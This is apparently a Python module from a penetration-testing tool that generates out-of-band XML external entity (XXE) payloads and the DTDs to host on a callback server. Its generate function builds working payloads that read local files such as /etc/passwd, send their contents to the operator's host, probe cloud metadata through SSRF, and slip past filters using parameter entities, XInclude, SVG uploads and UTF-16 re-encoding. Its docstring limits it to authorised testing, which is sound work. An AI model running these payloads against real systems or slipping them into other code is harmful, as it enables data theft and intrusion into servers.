"""XXE payload generator.

Produces the in-band XML payload to inject into the target plus, where
relevant, the external DTD that must be hosted on this catcher so the
target fetches it back. Standard out-of-band XXE techniques as taught by
PortSwigger / OWASP. For authorised testing only.
"""

PAYLOAD_TYPES = {
    "basic-dtd": {
        "label": "Basic OOB DTD",
        "desc": "External parameter entity pulls a DTD over HTTP, "
                "triggering DNS + HTTP callbacks. Simplest blind probe.",
    },
    "file-read": {
        "label": "File read exfil",
        "desc": "Reads a local file and exfiltrates its contents as an "
                "HTTP query parameter via a nested parameter entity.",
    },
    "ssrf": {
        "label": "SSRF probe",
        "desc": "Forces the parser to request an internal URL "
                "(cloud metadata, internal API, port scan).",
    },
    "parameter": {
        "label": "Parameter entity bypass",
        "desc": "Nested parameter entities — helps when direct external "
                "general entities are filtered.",
    },
    "xinclude": {
        "label": "XInclude (no DOCTYPE)",
        "desc": "Injects xi:include into an element value when you cannot "
                "control the DOCTYPE (WAF strips it).",
    },
    "svg": {
        "label": "SVG file upload",
        "desc": "XXE embedded in an SVG image for avatar/import/document "
                "upload endpoints processed server-side.",
    },
    "utf16": {
        "label": "UTF-16 / encoding bypass",
        "desc": "Same as basic but flagged for re-encoding to UTF-16/UTF-7 "
                "to slip past naive '<!DOCTYPE' string filters.",
    },
    "docx": {
        "label": "DOCX upload",
        "desc": "Poisoned Word document — XXE in an OOXML part. For "
                "endpoints that parse uploaded .docx server-side.",
        "office": True,
    },
    "xlsx": {
        "label": "XLSX upload",
        "desc": "Poisoned Excel workbook — XXE in an OOXML part. For "
                "endpoints that import/parse uploaded spreadsheets.",
        "office": True,
    },
}

# wrappers that transform a local path into an exfil-safe resource
WRAPPERS = {
    "none": "Raw file:// — fine for single-line files.",
    "php-base64": "php://filter base64 — survives multi-line/binary files "
                  "(PHP targets). Decode the base64 you receive.",
    "php-deflate": "php://filter deflate+base64 — smaller payload for large "
                   "files (PHP + zlib). gzip-inflate then it's raw bytes.",
}


def _http(host):
    return f"http://{host}"


def wrap_resource(path, wrapper="none"):
    """Turn a local path into the resource URI for the chosen wrapper."""
    # already a scheme? leave it.
    if "://" in path:
        return path
    if wrapper == "php-base64":
        return f"php://filter/convert.base64-encode/resource={path}"
    if wrapper == "php-deflate":
        return ("php://filter/zlib.deflate/convert.base64-encode/"
                f"resource={path}")
    return f"file://{path}"


def generate(ptype, host, probe_id, target_file="/etc/passwd",
             ssrf_url="http://169.254.169.254/latest/meta-data/",
             wrapper="none"):
    """Return dict with keys: payload, dtd (may be None), note."""
    h = host
    pid = probe_id
    base = _http(h)
    res = wrap_resource(target_file, wrapper)
    wnote = ("" if wrapper == "none"
             else f" [{wrapper}]")

    if ptype == "basic-dtd":
        payload = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE foo [\n'
            f'  <!ENTITY % xxe SYSTEM "{base}/{pid}.dtd">\n'
            '  %xxe;\n'
            ']>\n'
            '<root><data>&exfil;</data></root>'
        )
        dtd = (
            '<!ENTITY % file SYSTEM "file:///etc/hostname">\n'
            '<!ENTITY % wrap "<!ENTITY exfil SYSTEM '
            f"'{base}/{pid}?d=%file;'>\">\n"
            '%wrap;'
        )
        note = "Host the .dtd on this catcher. Inject the XML into the body."

    elif ptype == "file-read":
        payload = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE foo [\n'
            f'  <!ENTITY % file SYSTEM "{res}">\n'
            f'  <!ENTITY % dtd  SYSTEM "{base}/{pid}.dtd">\n'
            '  %dtd;\n'
            ']>\n'
            '<foo>&send;</foo>'
        )
        dtd = (
            '<!ENTITY % wrap "<!ENTITY send SYSTEM '
            f"'{base}/{pid}?c=%file;'>\">\n"
            '%wrap;'
        )
        if wrapper == "none":
            note = (f"Exfiltrates {target_file}. Multi-line files break the "
                    "URL — switch the wrapper to php-base64 for those.")
        else:
            note = (f"Exfiltrates {target_file} via {wrapper}. The 'c=' value "
                    "in the callback is base64 — decode it.")

    elif ptype == "ssrf":
        payload = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE foo [\n'
            f'  <!ENTITY ssrf SYSTEM "{ssrf_url}">\n'
            ']>\n'
            '<root><item>&ssrf;</item></root>'
        )
        dtd = None
        note = ("Inline entity, no external DTD. Watch the catcher for the "
                "echoed response or watch the target host's outbound request.")

    elif ptype == "parameter":
        payload = (
            '<?xml version="1.0"?>\n'
            '<!DOCTYPE foo [\n'
            f'  <!ENTITY % p1 SYSTEM "{base}/{pid}.dtd">\n'
            '  %p1;\n'
            '  %p3;\n'
            ']>\n'
            '<foo/>'
        )
        dtd = (
            f'<!ENTITY % p2 SYSTEM "{res}">\n'
            '<!ENTITY % p3 "<!ENTITY &#x25; exfil SYSTEM '
            f"'{base}/{pid}?x=%p2;'>\">\n"
            '%exfil;'
        )
        note = "Uses only parameter entities — bypasses general-entity filters."

    elif ptype == "xinclude":
        payload = (
            '<foo xmlns:xi="http://www.w3.org/2001/XInclude">\n'
            f'  <xi:include href="{base}/{pid}" parse="text"/>\n'
            '</foo>'
        )
        dtd = None
        note = ("No DOCTYPE used. Watch the catcher for GET /" + pid +
                ". Works when only a sub-element value is injectable.")

    elif ptype == "svg":
        payload = (
            '<?xml version="1.0" standalone="yes"?>\n'
            '<!DOCTYPE svg [\n'
            f'  <!ENTITY % ext SYSTEM "{base}/{pid}.dtd">\n'
            '  %ext;\n'
            ']>\n'
            '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">\n'
            '  <text>&exfil;</text>\n'
            '</svg>'
        )
        dtd = (
            f'<!ENTITY % file SYSTEM "{res}">\n'
            '<!ENTITY % wrap "<!ENTITY exfil SYSTEM '
            f"'{base}/{pid}?f=%file;'>\">\n"
            '%wrap;'
        )
        note = ("Save as .svg and upload to an image/import endpoint that "
                "parses XML server-side." + wnote)

    elif ptype == "utf16":
        payload = (
            '<?xml version="1.0" encoding="UTF-16"?>\n'
            '<!DOCTYPE foo [\n'
            f'  <!ENTITY % xxe SYSTEM "{base}/{pid}.dtd">\n'
            '  %xxe;\n'
            ']>\n'
            '<root>&exfil;</root>'
        )
        dtd = (
            '<!ENTITY % file SYSTEM "file:///etc/hostname">\n'
            '<!ENTITY % wrap "<!ENTITY exfil SYSTEM '
            f"'{base}/{pid}?d=%file;'>\">\n"
            '%wrap;'
        )
        note = ("Re-encode the payload to UTF-16LE/BE (or UTF-7) before "
                "sending to bypass filters matching the literal '<!DOCTYPE'.")

    else:
        raise ValueError(f"unknown payload type: {ptype}")

    return {"type": ptype, "payload": payload, "dtd": dtd, "note": note}
